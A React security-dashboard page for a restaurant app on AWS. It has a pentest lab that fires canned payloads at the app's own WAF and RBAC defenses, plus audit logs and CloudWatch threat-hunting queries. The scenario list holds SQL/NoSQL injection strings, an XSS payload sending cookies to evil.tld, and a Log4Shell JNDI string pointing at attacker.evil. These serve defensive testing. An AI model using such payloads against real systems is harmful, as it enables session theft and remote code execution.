import React, { useEffect, useState, useCallback } from 'react';
import { api, checkApiHealth } from '../services/apiClient.js';
import { DEMO_ACCOUNTS } from '../services/cognitoAuth.js';
import { loadAwsConfig, isLiveAwsConfigured } from '../config/awsConfig.js';
import { TEXT } from '../i18n.js';

const PENTEST_SCENARIOS = [
  {
    id: 'SQLI',
    name: 'SQL / NoSQL Injection',
    severity: 'CRITICAL',
    endpoint: 'POST /v1/bills',
    liveMethod: 'POST',
    livePath: '/bills',
    payload: `{"table_id": "' OR '1'='1 --", "note": {"$ne": null}}`,
    description: 'Chèn biểu thức thao túng truy vấn DB hoặc NoSQL operator injection.',
    descriptionEn: 'Inject SQL/NoSQL operators to bypass query filters or probe database.',
  },
  {
    id: 'XSS',
    name: 'Stored XSS qua tên món ăn',
    severity: 'HIGH',
    endpoint: 'POST /v1/menu',
    liveMethod: 'POST',
    livePath: '/menu',
    payload: `{"name": "<script>fetch('https://evil.tld?c='+document.cookie)<\\/script>", "price": 50000}`,
    description: 'Nhúng mã JavaScript độc hại để đánh cắp token khi thu ngân/chủ quán mở màn hình.',
    descriptionEn: 'Inject malicious JavaScript to steal session tokens from staff browsers.',
  },
  {
    id: 'LOG4J',
    name: 'Log4Shell / Known Bad Inputs',
    severity: 'CRITICAL',
    endpoint: 'POST /v1/bills/BILL-01/items',
    liveMethod: 'POST',
    livePath: '/bills/BILL-01/items',
    payload: `{"note": "\${jndi:ldap://attacker.evil/exploit}"}`,
    description: 'Gửi chuỗi JNDI / Path Traversal (../) thăm dò lỗ hổng thực thi mã từ xa.',
    descriptionEn: 'Send JNDI lookup or path traversal payloads blocked by AWSKnownBadInputs.',
  },
  {
    id: 'RBAC_ESCALATION',
    name: 'Leo thang đặc quyền (Broken Access Control)',
    severity: 'HIGH',
    endpoint: 'GET /v1/finance/daily',
    liveMethod: 'GET',
    livePath: '/finance/daily/2026-11-18',
    spoofedActor: 'nam.phucvu',
    spoofedRole: 'WAITER',
    payload: `Authorization: Bearer <WAITER_JWT> -> GET /v1/finance/daily`,
    description: 'Nhân viên phục vụ (WAITER) hoặc chưa xác thực gọi API doanh thu của ADMIN.',
    descriptionEn: 'Lower-privilege WAITER or unauthenticated caller accesses ADMIN finance API.',
  },
  {
    id: 'BRUTE_FORCE',
    name: 'Brute-force & DDoS Flood',
    severity: 'MEDIUM',
    endpoint: 'POST /v1/bills (1,200 req / 5 phút)',
    liveMethod: 'GET',
    livePath: '/tables',
    payload: 'Burst 120 req/s vượt ngưỡng API GW (50 RPS) & WAF RateLimitPerIP (1000/5m)',
    description: 'Tấn công làm cạn kiệt tài nguyên Lambda & tăng hóa đơn AWS.',
    descriptionEn: 'Flood requests exceeding API Gateway throttling & WAF IP rate limit.',
  },
  {
    id: 'PAYLOAD_OVER_10KB',
    name: 'Oversized Payload (> 10 KB)',
    severity: 'MEDIUM',
    endpoint: 'POST /v1/inventory/receipts',
    liveMethod: 'POST',
    livePath: '/inventory/receipts',
    payload: '{"note": "' + 'A'.repeat(10500) + '"} (10,512 bytes)',
    description: 'Gửi gói tin vượt trần 10 KB gây lỗi bộ nhớ hoặc chèn rác DynamoDB.',
    descriptionEn: 'Send oversized request body (>10 KB) rejected with 413 PAYLOAD_TOO_LARGE.',
  },
];

const LOGS_INSIGHTS_QUERIES = [
  {
    title: '1. Truy vết leo thang đặc quyền (Lambda RBAC_DENIED)',
    query: `fields @timestamp, user, user_groups, required_roles, resource, method, source_ip\n| filter event = "RBAC_DENIED"\n| sort @timestamp desc\n| limit 50`,
  },
  {
    title: '2. Điều tra Brute-force đăng nhập Cognito (CloudTrail InitiateAuth)',
    query: `fields eventTime, sourceIPAddress, errorCode, requestParameters.userId\n| filter eventSource = "cognito-idp.amazonaws.com" and eventName = "InitiateAuth"\n| stats count() by sourceIPAddress, errorCode`,
  },
  {
    title: '3. Thống kê request bị chặn bởi AWS WAF v2 (API Gateway Access Logs)',
    query: `fields requestTime, ip, httpMethod, resourcePath, status, wafResponse\n| filter status = 403 or status = 429\n| sort requestTime desc`,
  },
];

export default function SecurityDashboardPage({ session, lang = 'vi', showToast }) {
  const t = TEXT[lang] || TEXT.vi;
  const isEn = lang === 'en';

  const [auditData, setAuditData] = useState({ logs: [], metrics: {}, securitySettings: {} });
  const [statusFilter, setStatusFilter] = useState('ALL');
  const [roleFilter, setRoleFilter] = useState('ALL');
  const [keyword, setKeyword] = useState('');
  const [pentestResults, setPentestResults] = useState([]);
  const [targetLiveAws, setTargetLiveAws] = useState(false);
  const [healthResult, setHealthResult] = useState(null);
  const [selectedDetail, setSelectedDetail] = useState(null);

  const awsCfg = loadAwsConfig();
  const hasLiveAws = isLiveAwsConfigured(awsCfg);

  const loadSecurityData = useCallback(async () => {
    try {
      const res = await api.getAuditLogs(session, {
        status: statusFilter,
        role: roleFilter,
        keyword,
      });
      setAuditData(res);
    } catch (e) {
      showToast(e.message, 'err');
    }
  }, [session, statusFilter, roleFilter, keyword, showToast]);

  useEffect(() => {
    loadSecurityData();
  }, [loadSecurityData]);

  const handleToggleDefense = async (key, currentVal) => {
    try {
      await api.toggleSecurityDefense(session, key, !currentVal);
      showToast(
        `${key === 'wafEnabled' ? 'AWS WAF v2' : 'Lambda RBAC @require_roles'} → ${!currentVal ? 'ON' : 'OFF'}`,
        !currentVal ? 'ok' : 'info'
      );
      loadSecurityData();
    } catch (e) {
      showToast(e.message, 'err');
    }
  };

  const handleRunScenario = async (scenario) => {
    try {
      const res = await api.runPentestSimulation(session, scenario, { targetLiveAws: targetLiveAws && hasLiveAws });
      setPentestResults((prev) => [res, ...prev].slice(0, 12));
      loadSecurityData();
      showToast(
        res.blocked
          ? `${isEn ? 'BLOCKED' : 'CHẶN THÀNH CÔNG'} (${res.httpStatus}) — ${res.layer}`
          : `${isEn ? 'WARNING: Bypassed' : 'CẢNH BÁO: Tấn công lọt qua'} (${res.httpStatus})!`,
        res.blocked ? 'ok' : 'err'
      );
    } catch (e) {
      showToast(e.message, 'err');
    }
  };

  const handleRunAllScenarios = async () => {
    for (const sc of PENTEST_SCENARIOS) {
      const res = await api.runPentestSimulation(session, sc, { targetLiveAws: targetLiveAws && hasLiveAws });
      setPentestResults((prev) => [res, ...prev].slice(0, 12));
    }
    loadSecurityData();
    showToast(isEn ? 'Completed all 6 attack simulations.' : 'Đã chạy xong toàn bộ 6 bài test tấn công (Pentest Suite).', 'info');
  };

  const handleSmokeHealth = async () => {
    try {
      const res = await checkApiHealth();
      setHealthResult(res);
      showToast(`Smoke Test /health: HTTP ${res.status} (${res.latencyMs}ms)`, 'ok');
    } catch (e) {
      showToast((isEn ? 'Healthcheck failed: ' : 'Không kết nối được /health: ') + e.message, 'err');
    }
  };

  const wafOn = Boolean(auditData.securitySettings?.wafEnabled);
  const rbacOn = Boolean(auditData.securitySettings?.rbacStrictMode);
  const securityScore = 40 + (wafOn ? 30 : 0) + (rbacOn ? 25 : 0) + 5;
  const m = auditData.metrics || {};
  const alertAuditCount = auditData.logs.filter((l) => l.status === 'ALERT').length;

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 18 }}>
      {/* SOC Header Panel */}
      <div className="sec-panel">
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 14, marginBottom: 18 }}>
          <div>
            <div style={{ fontSize: 12, textTransform: 'uppercase', letterSpacing: 1.2, color: '#38bdf8', fontWeight: 700 }}>
              AWS DevSecOps Security Operations Center
            </div>
            <h2 style={{ margin: '4px 0 0 0', fontSize: 22 }}>{t.secTitle}</h2>
            <p style={{ margin: '4px 0 0 0', fontSize: 13, color: '#94a3b8' }}>{t.secSub}</p>
          </div>
          <div style={{ display: 'flex', gap: 10, alignItems: 'center', flexWrap: 'wrap' }}>
            <button type="button" className="btn btn-sm" onClick={handleSmokeHealth}>
              🩺 Smoke Test /health
            </button>
            <div
              style={{
                background: securityScore >= 90 ? '#064e3b' : '#7c2d12',
                border: `1px solid ${securityScore >= 90 ? '#10b981' : '#f97316'}`,
                padding: '8px 16px',
                borderRadius: 12,
                textAlign: 'center',
              }}
            >
              <div style={{ fontSize: 11, color: '#cbd5e1' }}>SECURITY SCORE</div>
              <div style={{ fontSize: 22, fontWeight: 800, color: '#fff' }}>{securityScore}/100</div>
            </div>
          </div>
        </div>

        {healthResult && (
          <div className="code-block" style={{ marginBottom: 16 }}>
            GET {healthResult.url} → HTTP {healthResult.status} ({healthResult.latencyMs}ms) → {JSON.stringify(healthResult.payload)}
          </div>
        )}

        {/* 4 thẻ KPI */}
        <div className="grid-4" style={{ marginBottom: 18 }}>
          <div className="sec-subcard">
            <div style={{ fontSize: 12.5, color: '#94a3b8' }}>{isEn ? 'WAF Attacks Blocked' : 'Tấn công WAF đã chặn'}</div>
            <div style={{ fontSize: 28, fontWeight: 800, color: '#38bdf8', marginTop: 4 }}>{m.wafBlockedCount || 0}</div>
            <div style={{ fontSize: 12, color: '#cbd5e1', marginTop: 4 }}>
              SQLi: {m.sqliBlockedCount || 0} • XSS: {m.xssBlockedCount || 0} • BadInput: {m.badInputsBlockedCount || 0}
            </div>
          </div>

          <div className="sec-subcard">
            <div style={{ fontSize: 12.5, color: '#94a3b8' }}>{isEn ? 'RBAC Violations (403)' : 'Vi phạm quyền RBAC (403)'}</div>
            <div style={{ fontSize: 28, fontWeight: 800, color: '#fbbf24', marginTop: 4 }}>{m.rbacDeniedCount || 0}</div>
            <div style={{ fontSize: 12, color: '#cbd5e1', marginTop: 4 }}>
              Metric filter: <code>RBAC_DENIED</code>
            </div>
          </div>

          <div className="sec-subcard">
            <div style={{ fontSize: 12.5, color: '#94a3b8' }}>{isEn ? 'Fraud & Loss Alerts' : 'Cảnh báo gian lận / thất thoát'}</div>
            <div style={{ fontSize: 28, fontWeight: 800, color: '#f87171', marginTop: 4 }}>{alertAuditCount}</div>
            <div style={{ fontSize: 12, color: '#cbd5e1', marginTop: 4 }}>
              UNPAID_BILL / INGREDIENT_MARKED_OUT
            </div>
          </div>

          <div className="sec-subcard">
            <div style={{ fontSize: 12.5, color: '#94a3b8' }}>{isEn ? 'AWS FinOps Monthly Est.' : 'FinOps Ngân sách AWS'}</div>
            <div style={{ fontSize: 28, fontWeight: 800, color: '#34d399', marginTop: 4 }}>
              {wafOn ? '~$9.22' : '~$0.20'}
            </div>
            <div style={{ fontSize: 12, color: '#cbd5e1', marginTop: 4 }}>
              {isEn ? 'Cap $10/mo • Toggle WAF for Pentest' : 'Trần $10/tháng • WAF bật theo phiên Pentest'}
            </div>
          </div>
        </div>

        {/* 5 Lớp Phòng Thủ */}
        <div className="sec-subcard">
          <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 10, marginBottom: 12 }}>
            <div>
              <h3 style={{ margin: 0, fontSize: 16 }}>🔒 {isEn ? '5-Layer Defense-in-Depth Status' : 'Trạng thái 5 Lớp Phòng Thủ (Defense-in-Depth)'}</h3>
              <div style={{ fontSize: 12.5, color: '#94a3b8' }}>
                {isEn
                  ? 'Toggle WAF / RBAC to compare Before vs After protection for Pentest evidence.'
                  : 'Gạt công tắc WAF / RBAC để so sánh Trước vs Sau bảo mật cho Thành viên 4 chụp ảnh báo cáo.'}
              </div>
            </div>
            <div style={{ display: 'flex', gap: 10, flexWrap: 'wrap' }}>
              <button
                type="button"
                className={`btn btn-sm ${wafOn ? 'btn-success' : 'btn-danger'}`}
                onClick={() => handleToggleDefense('wafEnabled', wafOn)}
              >
                {wafOn ? '🛡️ AWS WAF v2: ON' : '⚠️ AWS WAF v2: OFF'}
              </button>
              <button
                type="button"
                className={`btn btn-sm ${rbacOn ? 'btn-success' : 'btn-danger'}`}
                onClick={() => handleToggleDefense('rbacStrictMode', rbacOn)}
              >
                {rbacOn ? '🔑 Lambda RBAC: ON' : '⚠️ Lambda RBAC: OFF'}
              </button>
            </div>
          </div>

          <div className="grid-3" style={{ gap: 10 }}>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: '#34d399' }}>1. Edge & Storage (CloudFront + S3 OAC)</div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                HSTS, X-Frame-Options: DENY, XSS Protection, SSE-S3 AES256, Block Public Access.
              </div>
            </div>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: wafOn ? '#34d399' : '#f87171' }}>
                2. Web Firewall (AWS WAF v2 — 4 Rules)
              </div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                KnownBadInputs (Log4j), CommonRuleSet (XSS), SQLiRuleSet, RateLimit 1000/5m/IP.
              </div>
            </div>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: '#34d399' }}>3. Identity (Cognito SRP + TOTP MFA)</div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                allow_admin_create_user_only, mandatory MFA, 5 RBAC groups.
              </div>
            </div>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: rbacOn ? '#34d399' : '#f87171' }}>
                4. App Layer (Lambda @require_roles)
              </div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                Exact <code>cognito:groups</code> check, opaque 403, Idempotency-Key & 10 KB cap.
              </div>
            </div>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: '#34d399' }}>5. Audit & Backup (DynamoDB + PITR)</div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                Append-only <code>audit_logs</code> (PutItem only), 12-month retention, Glacier backup.
              </div>
            </div>
            <div style={{ background: '#0f172a', padding: 12, borderRadius: 8, fontSize: 13 }}>
              <div style={{ fontWeight: 700, color: '#38bdf8' }}>6. {isEn ? 'Cloud Endpoint' : 'Kết nối AWS'}</div>
              <div style={{ color: '#cbd5e1', marginTop: 4 }}>
                Region: <code>{awsCfg.awsRegion}</code> • {hasLiveAws ? awsCfg.apiGatewayUrl : (isEn ? 'Local Sandbox' : 'Sandbox cục bộ')}
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* Phòng Lab Giả Lập Tấn Công Hacker */}
      <div className="card">
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 10, marginBottom: 14 }}>
          <div>
            <h3 style={{ margin: 0, fontSize: 18 }}>
              ⚔️ {isEn ? 'Anti-Hacker Attack Lab (Before vs After WAF)' : 'Phòng Lab Giả Lập Tấn Công Hacker (Trước vs Sau WAF)'}
            </h3>
            <p style={{ margin: '4px 0 0 0', fontSize: 13, color: 'var(--text-muted)' }}>
              {isEn
                ? 'Fire test attack payloads against the local defense simulator or your live AWS API Gateway.'
                : 'Bấm gửi payload tấn công để kiểm chứng phản ứng của hệ thống khi BẬT vs TẮT phòng thủ.'}
            </p>
          </div>
          <div style={{ display: 'flex', gap: 10, alignItems: 'center', flexWrap: 'wrap' }}>
            {hasLiveAws && (
              <label style={{ display: 'inline-flex', alignItems: 'center', gap: 6, fontSize: 13, fontWeight: 600 }}>
                <input type="checkbox" checked={targetLiveAws} onChange={(e) => setTargetLiveAws(e.target.checked)} />
                {isEn ? 'Probe Live AWS API Gateway' : 'Bắn thẳng lên AWS API Gateway thật'}
              </label>
            )}
            <button type="button" className="btn btn-primary" onClick={handleRunAllScenarios}>
              🚀 {isEn ? 'Run All 6 Probes' : 'Chạy tất cả 6 Kịch bản'}
            </button>
          </div>
        </div>

        <div className="grid-3">
          {PENTEST_SCENARIOS.map((sc) => (
            <div
              key={sc.id}
              style={{
                border: '1px solid var(--border)',
                borderRadius: 12,
                padding: 14,
                display: 'flex',
                flexDirection: 'column',
                justifyContent: 'space-between',
                gap: 10,
              }}
            >
              <div>
                <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 6 }}>
                  <span className={`badge ${sc.severity === 'CRITICAL' ? 'badge-red' : sc.severity === 'HIGH' ? 'badge-amber' : 'badge-blue'}`}>
                    {sc.severity}
                  </span>
                  <code style={{ fontSize: 11.5, color: 'var(--text-muted)' }}>{sc.endpoint}</code>
                </div>
                <div style={{ fontWeight: 700, fontSize: 15 }}>{sc.name}</div>
                <div style={{ fontSize: 12.5, color: 'var(--text-muted)', marginTop: 4 }}>
                  {isEn ? sc.descriptionEn : sc.description}
                </div>
                <div className="code-block" style={{ marginTop: 8, padding: 8, fontSize: 11 }}>
                  {sc.payload.slice(0, 120)}
                  {sc.payload.length > 120 ? '...' : ''}
                </div>
              </div>
              <button type="button" className="btn btn-sm btn-danger" onClick={() => handleRunScenario(sc)}>
                ⚡ {isEn ? 'Send Attack Payload' : 'Bắn Payload Thử nghiệm'}
              </button>
            </div>
          ))}
        </div>

        {pentestResults.length > 0 && (
          <div style={{ marginTop: 18 }}>
            <h4 style={{ margin: '0 0 10px 0' }}>{isEn ? 'Pentest Evidence Log' : 'Kết quả Phản ứng Hệ thống (Bằng chứng Pentest)'}</h4>
            <table className="data-table">
              <thead>
                <tr>
                  <th>{isEn ? 'Time' : 'Thời gian'}</th>
                  <th>{isEn ? 'Scenario' : 'Kịch bản'}</th>
                  <th>HTTP</th>
                  <th>{isEn ? 'Layer' : 'Lớp xử lý'}</th>
                  <th>JSON</th>
                </tr>
              </thead>
              <tbody>
                {pentestResults.map((r, i) => (
                  <tr key={i}>
                    <td style={{ fontSize: 12 }}>{new Date(r.timestamp).toLocaleTimeString('vi-VN')}</td>
                    <td style={{ fontWeight: 700 }}>{r.name}</td>
                    <td>
                      <span className={`badge ${r.blocked ? 'badge-green' : 'badge-red'}`}>
                        {r.blocked ? `🛡️ ${r.httpStatus} BLOCKED` : `⚠️ ${r.httpStatus} BYPASSED`}
                      </span>
                    </td>
                    <td style={{ fontSize: 13 }}>{r.layer}</td>
                    <td>
                      <code style={{ fontSize: 11.5 }}>{JSON.stringify(r.responseBody)}</code>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </div>

      {/* Nhật ký Kiểm toán Bất biến */}
      <div className="card">
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 10, marginBottom: 12 }}>
          <div>
            <h3 style={{ margin: 0 }}>📜 {isEn ? 'Immutable Audit Logs (GET /v1/audit-logs)' : 'Nhật ký Kiểm toán Bất biến (GET /v1/audit-logs)'}</h3>
            <p style={{ margin: '2px 0 0 0', fontSize: 13, color: 'var(--text-muted)' }}>
              {isEn
                ? '12-month DynamoDB retention (PutItem-only IAM), records writes, RBAC_DENIED & WAF blocks.'
                : 'Lưu trữ 12 tháng trên DynamoDB (Append-Only), ghi mọi thao tác dữ liệu, từ chối quyền RBAC & chặn WAF.'}
            </p>
          </div>
          <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
            <input
              className="input"
              style={{ width: 200 }}
              placeholder={isEn ? 'Filter user, action, IP...' : 'Tìm user, action, IP...'}
              value={keyword}
              onChange={(e) => setKeyword(e.target.value)}
            />
            <select className="select" style={{ width: 150 }} value={statusFilter} onChange={(e) => setStatusFilter(e.target.value)}>
              <option value="ALL">{isEn ? 'All statuses' : 'Mọi trạng thái'}</option>
              <option value="BLOCKED">BLOCKED (WAF)</option>
              <option value="DENIED">DENIED (RBAC)</option>
              <option value="ALERT">ALERT</option>
              <option value="SUCCESS">SUCCESS</option>
            </select>
            <select className="select" style={{ width: 150 }} value={roleFilter} onChange={(e) => setRoleFilter(e.target.value)}>
              <option value="ALL">{isEn ? 'All roles' : 'Mọi vai trò'}</option>
              <option value="ADMIN">ADMIN</option>
              <option value="RECEPTION">RECEPTION</option>
              <option value="WAITER">WAITER</option>
              <option value="KITCHEN">KITCHEN</option>
              <option value="INVENTORY">INVENTORY</option>
              <option value="PUBLIC_INTERNET">PUBLIC_INTERNET</option>
            </select>
          </div>
        </div>

        <div style={{ overflowX: 'auto' }}>
          <table className="data-table">
            <thead>
              <tr>
                <th>{isEn ? 'Time' : 'Thời gian'}</th>
                <th>Actor / IP</th>
                <th>{isEn ? 'Role' : 'Vai trò'}</th>
                <th>{isEn ? 'Action' : 'Hành động'}</th>
                <th>{isEn ? 'Resource' : 'Đối tượng'}</th>
                <th>{isEn ? 'Status' : 'Trạng thái'}</th>
                <th>JSON</th>
              </tr>
            </thead>
            <tbody>
              {auditData.logs.map((log) => (
                <tr key={log.event_id}>
                  <td style={{ fontSize: 12 }}>{new Date(log.timestamp).toLocaleString('vi-VN')}</td>
                  <td>
                    <div style={{ fontWeight: 700 }}>{log.actor}</div>
                    <div style={{ fontSize: 11.5, color: 'var(--text-muted)' }}>{log.source_ip}</div>
                  </td>
                  <td><span className="badge badge-gray">{log.role}</span></td>
                  <td><code>{log.action}</code></td>
                  <td style={{ fontSize: 13 }}>{log.resource}</td>
                  <td>
                    <span
                      className={`badge ${
                        log.status === 'SUCCESS'
                          ? 'badge-green'
                          : log.status === 'BLOCKED'
                          ? 'badge-blue'
                          : log.status === 'DENIED'
                          ? 'badge-amber'
                          : 'badge-red'
                      }`}
                    >
                      {log.status}
                    </span>
                  </td>
                  <td>
                    <button type="button" className="btn btn-sm" onClick={() => setSelectedDetail(log)}>
                      JSON
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      {/* Bảng đối chiếu Cognito sub & Truy vấn CloudWatch Logs Insights (CyberDefenders style) */}
      <div className="grid-2" style={{ alignItems: 'start' }}>
        <div className="card">
          <h3 style={{ marginTop: 0 }}>🔍 {isEn ? 'Cognito sub ↔ Username Lookup (CloudTrail)' : 'Bảng Đối Chiếu Cognito sub ↔ Username (CloudTrail)'}</h3>
          <p style={{ fontSize: 13, color: 'var(--text-muted)', marginTop: 0 }}>
            {isEn
              ? 'CloudTrail InitiateAuth logs only store sub UUIDs. Map suspicious sub IDs to staff accounts here.'
              : 'CloudTrail ghi sự kiện đăng nhập Cognito chỉ chứa mã sub. Dùng bảng này đối chiếu khi thấy lỗi NotAuthorizedException.'}
          </p>
          <table className="data-table">
            <thead>
              <tr>
                <th>Cognito <code>sub</code></th>
                <th>Username</th>
                <th>Role</th>
              </tr>
            </thead>
            <tbody>
              {DEMO_ACCOUNTS.map((acc) => (
                <tr key={acc.sub}>
                  <td><code style={{ fontSize: 11.5 }}>{acc.sub}</code></td>
                  <td style={{ fontWeight: 700 }}>{acc.username}</td>
                  <td><span className="badge badge-amber">{acc.role}</span></td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>

        <div className="card">
          <h3 style={{ marginTop: 0 }}>🕵️ {isEn ? 'AWS CloudWatch Logs Insights Queries (Threat Hunting)' : 'Truy vấn CloudWatch Logs Insights (Giống CyberDefenders)'}</h3>
          <div style={{ display: 'flex', flexDirection: 'column', gap: 12 }}>
            {LOGS_INSIGHTS_QUERIES.map((q) => (
              <div key={q.title}>
                <div style={{ fontSize: 13, fontWeight: 700, marginBottom: 4 }}>{q.title}</div>
                <pre className="code-block" style={{ margin: 0, fontSize: 11.5 }}>{q.query}</pre>
              </div>
            ))}
          </div>
        </div>
      </div>

      {selectedDetail && (
        <div className="modal-backdrop">
          <div className="modal-box">
            <h3 style={{ marginTop: 0 }}>Audit Event: {selectedDetail.event_id}</h3>
            <pre className="code-block">{JSON.stringify(selectedDetail, null, 2)}</pre>
            <div style={{ display: 'flex', justifyContent: 'flex-end', marginTop: 12 }}>
              <button type="button" className="btn btn-primary" onClick={() => setSelectedDetail(null)}>
                {isEn ? 'Close' : 'Đóng'}
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
